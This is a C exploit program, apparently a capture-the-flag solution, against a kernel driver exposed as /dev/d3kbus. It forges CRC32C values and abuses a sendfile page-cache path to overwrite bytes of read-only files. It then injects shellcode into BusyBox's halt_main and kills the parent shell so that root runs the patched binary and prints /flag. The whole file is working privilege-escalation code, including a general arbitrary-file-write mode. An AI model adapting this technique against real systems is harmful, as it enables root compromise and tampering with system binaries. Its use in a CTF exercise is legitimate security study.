#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/sendfile.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

#define D3KBUS_IOC_CREATE    0xc0186101UL
#define D3KBUS_IOC_SUBSCRIBE 0xc0286102UL

#define D3KBUS_SUB_SHARED_EXTERNAL 2
#define D3KBUS_SUB_CRC32C         4

struct d3kbus_ioc_create {
    uint32_t queue_limit;
    uint16_t max_subscribers;
    uint16_t flags;
    int32_t producer_fd;
    uint32_t channel_id;
    uint64_t channel_cookie;
} __attribute__((packed));

struct d3kbus_ioc_subscribe {
    uint64_t channel_cookie;
    uint32_t flags;
    uint32_t window_offset;
    uint32_t window_length;
    uint32_t stream_value;
    uint32_t stream_mask;
    int32_t subscriber_fd;
    uint32_t reserved[2];
} __attribute__((packed));

struct d3kbus_wire_header {
    uint32_t magic;
    uint16_t header_length;
    uint16_t flags;
    uint32_t payload_length;
    uint32_t stream_id;
    uint32_t user_tag;
    uint32_t reserved;
    uint64_t opaque;
} __attribute__((packed));

struct d3kbus_frame_header {
    uint32_t magic;
    uint16_t header_length;
    uint16_t flags;
    uint32_t channel_id;
    uint32_t stream_id;
    uint64_t sequence;
    uint64_t opaque;
    uint32_t user_tag;
    uint32_t payload_length;
    uint32_t window_offset;
    uint32_t reserved;
} __attribute__((packed));

static void die(const char *what)
{
    perror(what);
    exit(1);
}

static uint32_t crc32c(const void *buf_, size_t len)
{
    const uint8_t *buf = buf_;
    uint32_t crc = 0xffffffffU;

    while (len--) {
        crc ^= *buf++;
        for (int i = 0; i < 8; i++)
            crc = (crc >> 1) ^ (0x82f63b78U & -(crc & 1));
    }
    return ~crc;
}

/*
 * CRC32C is affine over GF(2).  Compute the four-byte user_tag that makes
 * crc32c(prefix) equal want.
 */
static uint32_t forge_user_tag(uint8_t *prefix, size_t len, size_t tag_off,
                               uint32_t want)
{
    uint32_t basis[32] = {0}, comb[32] = {0};
    uint32_t zero = 0;
    memcpy(prefix + tag_off, &zero, 4);
    uint32_t base = crc32c(prefix, len);

    for (unsigned i = 0; i < 32; i++) {
        uint32_t tag = 1U << i;
        memcpy(prefix + tag_off, &tag, 4);
        uint32_t v = crc32c(prefix, len) ^ base;
        uint32_t m = 1U << i;

        for (int b = 31; b >= 0; b--) {
            if (!(v & (1U << b)))
                continue;
            if (basis[b]) {
                v ^= basis[b];
                m ^= comb[b];
            } else {
                basis[b] = v;
                comb[b] = m;
                break;
            }
        }
    }

    uint32_t v = want ^ base, answer = 0;
    for (int b = 31; b >= 0; b--) {
        if (!(v & (1U << b)))
            continue;
        if (!basis[b]) {
            fprintf(stderr, "CRC32C linear system is singular\n");
            exit(1);
        }
        v ^= basis[b];
        answer ^= comb[b];
    }
    memcpy(prefix + tag_off, &answer, 4);
    if (crc32c(prefix, len) != want) {
        fprintf(stderr, "internal CRC32C forging failure\n");
        exit(1);
    }
    return answer;
}

static void pagecache_write4(const char *path, uint32_t target_off,
                             uint32_t value)
{
    const uint32_t window_len = 20;
    const uint32_t page_size = 4096;
    uint32_t source_off = target_off & ~(page_size - 1);
    uint32_t relative_target = target_off - source_off;
    uint32_t window_off = relative_target - (window_len - 4);
    struct d3kbus_ioc_create create = {
        .queue_limit = 8,
        .max_subscribers = 2,
    };
    struct d3kbus_ioc_subscribe sub = {
        .flags = D3KBUS_SUB_SHARED_EXTERNAL | D3KBUS_SUB_CRC32C,
        .window_offset = window_off,
        .window_length = window_len,
    };
    struct d3kbus_ioc_subscribe dummy = {
        .flags = 1, /* regular/full projection */
    };
    struct d3kbus_wire_header wire = {
        .magic = 0x3361626e,       /* "nba3" */
        .header_length = 0x20,
    };
    struct stat st;
    uint8_t window_data[window_len - 4], prefix[48 + window_len - 4];
    size_t source_len;
    int ctl = -1, file = -1;

    if ((target_off & 3) || relative_target < 16)
        die("unaligned/too-small target offset");
    if ((ctl = open("/dev/d3kbus", O_RDONLY | O_CLOEXEC)) < 0)
        die("open /dev/d3kbus");
    if (ioctl(ctl, D3KBUS_IOC_CREATE, &create) < 0)
        die("D3KBUS_IOC_CREATE");

    sub.channel_cookie = create.channel_cookie;
    if (ioctl(ctl, D3KBUS_IOC_SUBSCRIBE, &sub) < 0)
        die("D3KBUS_IOC_SUBSCRIBE");
    /*
     * The deferred external CRC-store optimization is enabled only when a
     * record has more than one recipient.  The regular subscriber makes the
     * target subscriber take that path.
     */
    dummy.channel_cookie = create.channel_cookie;
    if (ioctl(ctl, D3KBUS_IOC_SUBSCRIBE, &dummy) < 0)
        die("D3KBUS_IOC_SUBSCRIBE dummy");

    if ((file = open(path, O_RDONLY | O_CLOEXEC)) < 0)
        die("open victim");
    if (fstat(file, &st) < 0)
        die("fstat victim");
    if (st.st_size <= (off_t)target_off + 3) {
        fprintf(stderr, "victim size unsupported: %lld\n",
                (long long)st.st_size);
        exit(1);
    }
    source_len = st.st_size - source_off;
    if (source_len > page_size)
        source_len = page_size;
    ssize_t got = pread(file, window_data, sizeof(window_data),
                        target_off - sizeof(window_data));
    if (got != (ssize_t)sizeof(window_data))
        die("pread victim window");

    struct d3kbus_frame_header frame = {
        .magic = 0x74747261,       /* "artt" */
        .header_length = 0x30,
        .flags = 3,                /* window projection + CRC32C */
        .channel_id = create.channel_id,
        .stream_id = 0,
        .sequence = 1,
        .opaque = 0,
        .payload_length = window_len,
        .window_offset = window_off,
    };
    memcpy(prefix, &frame, sizeof(frame));
    memcpy(prefix + sizeof(frame), window_data, sizeof(window_data));
    wire.user_tag =
        forge_user_tag(prefix, sizeof(prefix),
                       __builtin_offsetof(struct d3kbus_frame_header, user_tag),
                       value);

    wire.payload_length = source_len;
    if (write(create.producer_fd, &wire, sizeof(wire)) != sizeof(wire))
        die("write wire header");
    off_t off = source_off;
    /*
     * sendfile() takes the do_splice_direct() path.  Its internal pipe has
     * pipe->files == 0, which is the condition under which d3kbus permits
     * page-cache-backed external segments.  A normal user pipe has files=2
     * and silently falls back to copying.
     */
    ssize_t n = sendfile(create.producer_fd, file, &off, source_len);
    if (n != (ssize_t)source_len)
        die("sendfile victim->producer");

    /*
     * Publishing/CRC commit occurs synchronously in splice().  Drain the
     * delivery anyway so teardown has no queued frame.
     */
    uint8_t delivery[48 + window_len];
    n = read(sub.subscriber_fd, delivery, sizeof(delivery));
    if (n != (ssize_t)sizeof(delivery))
        die("read subscriber delivery");

    fprintf(stderr,
            "[+] %s[%u..%u] <- %02x %02x %02x %02x "
            "(channel=%u tag=%08x crc=%08x)\n",
            path, target_off, target_off + 3,
            value & 0xff, (value >> 8) & 0xff,
            (value >> 16) & 0xff, value >> 24,
            create.channel_id, wire.user_tag,
            crc32c(delivery, sizeof(delivery) - 4));

    close(file);
    close(dummy.subscriber_fd);
    close(sub.subscriber_fd);
    close(create.producer_fd);
    close(ctl);
}

static void patch_busybox_halt_main(void)
{
    /*
     * /sbin/poweroff is a BusyBox applet.  The root rcS invokes it after the
     * unprivileged shell exits.  Its applet_main table points at halt_main,
     * whose file offset is 0x1ea059.  Preserve the four-byte ENDBR64 and
     * replace the body with open("/flag"), read(), write(1), then spin.
     */
    static const uint8_t shellcode[] = {
        0x31, 0xc0,                         /* xor eax,eax */
        0x50,                               /* push rax */
        0x48, 0xbb, 0x2f, 0x66, 0x6c, 0x61,
        0x67, 0x00, 0x00, 0x00,             /* mov rbx,"/flag" */
        0x53,                               /* push rbx */
        0x48, 0x89, 0xe7,                   /* mov rdi,rsp */
        0x31, 0xf6,                         /* xor esi,esi */
        0xb0, 0x02,                         /* mov al,2 (open) */
        0x0f, 0x05,                         /* syscall */
        0x89, 0xc7,                         /* mov edi,eax */
        0x48, 0x89, 0xe6,                   /* mov rsi,rsp */
        0xba, 0x00, 0x01, 0x00, 0x00,       /* mov edx,0x100 */
        0x31, 0xc0,                         /* xor eax,eax (read) */
        0x0f, 0x05,                         /* syscall */
        0x89, 0xc2,                         /* mov edx,eax */
        0xbf, 0x01, 0x00, 0x00, 0x00,       /* mov edi,1 */
        0xb8, 0x01, 0x00, 0x00, 0x00,       /* mov eax,1 (write) */
        0x0f, 0x05,                         /* syscall */
        0xeb, 0xfe,                         /* spin: jmp spin */
    };
    enum { PATCH_OFF = 0x1ea05c };
    uint8_t patch[1 + sizeof(shellcode) + 3];
    size_t patch_len = (1 + sizeof(shellcode) + 3) & ~3U;
    int fd = open("/bin/busybox", O_RDONLY | O_CLOEXEC);

    if (fd < 0)
        die("open busybox");
    if (pread(fd, patch, patch_len, PATCH_OFF) != (ssize_t)patch_len)
        die("pread busybox patch");
    close(fd);
    if (patch[0] != 0xfa) {
        fprintf(stderr, "unexpected BusyBox build at halt_main\n");
        exit(1);
    }

    memcpy(patch + 1, shellcode, sizeof(shellcode));
    memset(patch + 1 + sizeof(shellcode), 0x90,
           patch_len - 1 - sizeof(shellcode));
    for (size_t i = 0; i < patch_len; i += 4) {
        uint32_t word;
        memcpy(&word, patch + i, sizeof(word));
        pagecache_write4("/bin/busybox", PATCH_OFF + i, word);
    }
}

int main(int argc, char **argv)
{
    if (argc == 4) {
        uint32_t off = strtoul(argv[2], NULL, 0);
        uint32_t value = strtoul(argv[3], NULL, 0);
        pagecache_write4(argv[1], off, value);
        return 0;
    }

    patch_busybox_halt_main();
    puts("[+] patched BusyBox halt_main; handing control back to root rcS");
    fflush(stdout);

    /*
     * Kill the ctf shell that is waiting for us.  Its root parent resumes rcS
     * and executes poweroff, thereby entering the patched applet as uid 0.
     */
    if (kill(getppid(), SIGKILL) < 0)
        die("kill parent shell");
    sleep(10);
    return 0;
}
